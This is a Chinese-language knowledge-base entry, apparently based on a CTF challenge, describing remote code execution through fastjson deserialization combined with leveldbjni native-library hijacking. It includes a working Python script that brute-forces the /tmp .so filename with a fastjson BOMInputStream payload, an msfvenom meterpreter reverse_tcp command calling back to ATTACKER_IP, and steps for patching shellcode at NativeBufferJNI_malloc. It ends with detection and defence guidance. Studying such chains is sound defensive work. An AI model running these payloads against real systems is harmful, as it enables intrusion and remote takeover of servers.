---
id: web-java-deser-fastjson-leveldbjni-native-lib-pointer-hijack-rce
title: fastjson 读写任意文件 + leveldbjni 原生库指针劫持：BOMInputStream 逐字节枚举 /tmp 下 so 文件名，patch NativeBufferJNI_malloc 偏移写入 shellcode，触发 leveldb 重载执行
type: scenario
domain: web
path: web/java/deserialization/fastjson
technique: fastjson-file-rw-leveldbjni-native-lib-hijack-rce
tags:
- java
- fastjson
- leveldbjni
- jni
- native-library
- file-write
- file-read
- shellcode
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V867
  verified_at: '2026-11-16T16:31:36+08:00'
  notes: 已对照 9981 fastjson 题与截图核对：BOMInputStream/ReaderInputStream/URLReader netdoc:///tmp/ 逐字节枚举得到 libleveldbjni-64-1-<随机>.8、Black Hat slides 的 NativeBufferJNI_malloc 偏移 0x197b0、/copy 的 bash cp 覆盖 .bak、msf shellcode 与 meterpreter 回连均一致；已修正 PoC JSON 拼接缺失的逗号。fastjson 版本原文未标注；PoC 未本地执行
url: /docs/web/java/deserialization/fastjson/web-java-deser-fastjson-leveldbjni-native-lib-pointer-hijack-rce/
draft: false
kb_aliases:
- fastjson 原生库劫持
- leveldbjni RCE
- libleveldbjni so patch
- NativeBufferJNI_malloc shellcode
- Pointer Hijacking
- BOMInputStream 文件枚举
---

## 一句话结论

目标同时引入 fastjson 与 `org.fusesource.leveldbjni` 时，可用 fastjson 的 BOMInputStream+URLReader 链路逐字符枚举 `/tmp` 下 leveldbjni 解压出的原生库文件名，再用 fastjson 任意文件写把 patch 过的 `libleveldbjni*.so` 写回（存在同名文件时落成 `.bak`，借应用自带 copy 接口覆盖原文件），最后访问触发 leveldb 初始化的接口重新加载 so，在原库 `NativeBufferJNI_malloc` 函数的固定文件偏移处跳入 msfvenom shellcode，获得反向 shell。

## 原理

- **leveldbjni 的加载方式**：`org.fusesource.leveldbjni` 在首次打开数据库时会把内置的原生库释放到 `/tmp`，文件名形如 `libleveldbjni-64-1-<随机数>.8`；之后 JNI 调用 `org.fusesource.leveldbjni.internal.NativeBuffer$NativeBufferJNI#malloc` 进入该 so。攻击者若能覆盖这个 so 并让进程重新加载，即获得以应用权限执行的原生代码。
- **注入点**：`NativeBufferJNI_malloc` 在 so 文件中的偏移固定（示例版本为 `0x197b0`）。该处指令空间不足，做法是把函数入口 patch 成跳转（如 `jmp` 到空闲代码区或某个足够大的函数体），再把 msfvenom 生成的 `linux/x64/meterpreter/reverse_tcp` shellcode 放到目标位置；重新触发 JNI 调用时执行 shellcode。
- **文件名枚举（fastjson 文件读原语）**：fastjson 允许嵌套 `@type` 实例化 commons-io 的 `BOMInputStream`/`ReaderInputStream` 与 `jdk.nashorn.api.scripting.URLReader`，`url` 用 `netdoc:///tmp/` 读取本地路径，`boms` 传入按“已猜前缀 + 待测字节”构造的字节序列。只有该前缀在文件系统中真实存在时响应才包含 `bytes` 特征，借此逐字符爆破出 `/tmp` 下随机后缀的 so 文件名。
- **写回（fastjson 文件写原语 + 应用逻辑）**：用 fastjson 写文件链把修改后的 so 写入同一路径；若目标已存在，写入框架会把新文件落成 `<原名>.bak`。目标应用恰好提供 copy 接口（`/copy`）：遍历 `/tmp` 下所有 `.8.bak` 文件并 `bash -c cp <x>.8.bak <x>.8`，把 `.bak` 覆盖回原名——这一步把“只能写 .bak”转换成对原 so 的完整覆盖。
- **触发**：再次访问会初始化 leveldb 的接口（如 `/test`），库加载或 JNI 调用经过被 patch 的函数即执行 shellcode。
- **为什么可行**：文件名随机只防惰性猜测，BOMInputStream 的文件存在性判定提供了按字节枚举渠道；so 位于 /tmp 且进程对其有写权限；应用自带 copy 逻辑补上了“存在即写 .bak”的最后一块。

## 触发条件

- Java 应用使用 fastjson（1.2.x，autoType 可触发相关 gadget）且类路径存在 commons-io、nashorn，并引入 `org.fusesource.leveldbjni`。
- 存在可访问的 fastjson 反序列化入口（本例为 `/hello`）。
- 应用在运行中会初始化 leveldb（访问特定接口），使 so 被释放到 `/tmp` 并可被重新加载。
- 存在把 `.8.bak` 复制回原名的文件操作接口（本例 `/copy`），或攻击者可通过其它方式覆盖原文件。
- 应用进程对 `/tmp` 下 so 有写权限；目标可出网（反向 shell）。

## 利用步骤

1. 先访问一次初始化接口（如 `/test`），让 leveldbjni 释放数据库与 `libleveldbjni-64-1-<随机>.8`。
2. 用 fastjson BOMInputStream 文件枚举脚本逐字符猜出 `/tmp` 下 so 的完整文件名（响应含 `bytes` 的猜测即命中）。
3. 本地复制同版本 `libleveldbjni*.so`，用 msfvenom 生成 `linux/x64/meterpreter/reverse_tcp` shellcode，按 PPT/分析确定的偏移 `0x197b0` 将函数入口改为跳转，并把 shellcode 放入空闲代码区/大函数体内，保存修改后的 so。
4. 用 fastjson 写文件链把修改后的 so 上传到 `/tmp/<枚举出的文件名>`；由于同名已存在，实际落盘为 `<文件名>.bak`。
5. 调用 `/copy`（或等价逻辑），把 `.8.bak` 覆盖回原 so 文件名。
6. 再次访问初始化接口触发 leveldb 重载/JNI 调用，监听端收到 meterpreter 反向 shell。

## PoC

文件名枚举（文章步骤一核心逻辑）：

```python
import requests, string

HOST = "http://target:8080"
result = []

def get_array_data(ch):
    out = []
    for c in result:
        out.append(str(ord(c)))
    out.append(str(ord(ch)))
    return ",".join(out)

def poc(ch):
    jsonstr = (
        '{"abc":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.input.BOMInputStream",'
        '"delegate":{"@type":"org.apache.commons.io.input.ReaderInputStream",'
        '"reader":{"@type":"jdk.nashorn.api.scripting.URLReader","url":"netdoc:///tmp/"},'
        '"charsetName":"utf-8","bufferSize":1024},'
        '"boms":[{"charsetName":"utf-8","bytes":[%s]}]},"address":{"$ref":"$.abc.BOM"}}'
    )
    data = {"data": jsonstr % get_array_data(ch)}
    rsp = requests.post(HOST + "/hello", data=data)
    return "bytes" in rsp.text

while True:
    for ch in string.printable + "\r\n":
        if poc(ch):
            result.append(ch)
            print("step1>", "".join(result))
            break
```

Shellcode 与补丁：

```bash
msfvenom -a x64 --platform linux -p linux/x64/meterpreter/reverse_tcp \
  LHOST=ATTACKER_IP LPORT=4444 > shellcode
# 将 shellcode 放到 so 的空闲代码区，并在 NativeBufferJNI_malloc 入口（文件偏移 0x197b0）patch 跳转
# 上传后：
POST /copy HTTP/1.1
Host: target:8080
# 访问 /test 再次触发 leveldb 初始化
```

## 变体与关联

- **fastjson 文件读写原语**：BOMInputStream/ReaderInputStream/URLReader 组合的本地文件读取与 BOM 逐字节判定，可脱离本次 so 劫持复用于枚举任意目录/文件名；fastjson 文件写落地约束与其它写入点见 [[web-java-deser-fastjson-file-write-to-rce]]。
- **原生库劫持通用性**：任何把 native 库释放到可写目录（/tmp、用户目录）的 JNI 组件都可套用“枚举库文件名 → 改库 → 触发重载”的流程；Java 侧对 JNI 库的加载点可通过监控 `/tmp` 下的 `lib*` 释放与 `System.load`/JNI 调用定位。
- **指针劫持来源**：该手法源自 Black Hat USA 2021 议题（fastjson+leveldbjni 组合），核心是“可控文件写 + 原生库函数指针改写”。
- **边界**：so 版本不同则偏移不同，需本地比对或动态定位；应用若以只读挂载 /tmp、禁止 leveldb 重新初始化或校验 so 哈希，则链断。

## 检测与防御

- **依赖与配置**：升级 fastjson（开启 safeMode/更新版本），移除不必要的 leveldbjni 或确保原生库从只读目录加载；开启 `-Djdk.nashorn` 限制、commons-io 版本治理。
- **行为检测**：监控 fastjson 请求中出现 `BOMInputStream`、`ReaderInputStream`、`URLReader`、`netdoc://`、`$ref` 等特征；告警 `/tmp` 下出现 `.bak` 后缀原生库与新 so 覆盖；监控 `/copy` 类接口的异常调用。
- **主机**：校验 `/tmp` 下 JNI 库哈希/属主，禁止应用目录之外的库加载（`LD_LIBRARY_PATH` 隔离）；对 leveldb 初始化接口做访问控制与频率限制。
- **网络**：限制应用出网，发现异常反向连接及时隔离。
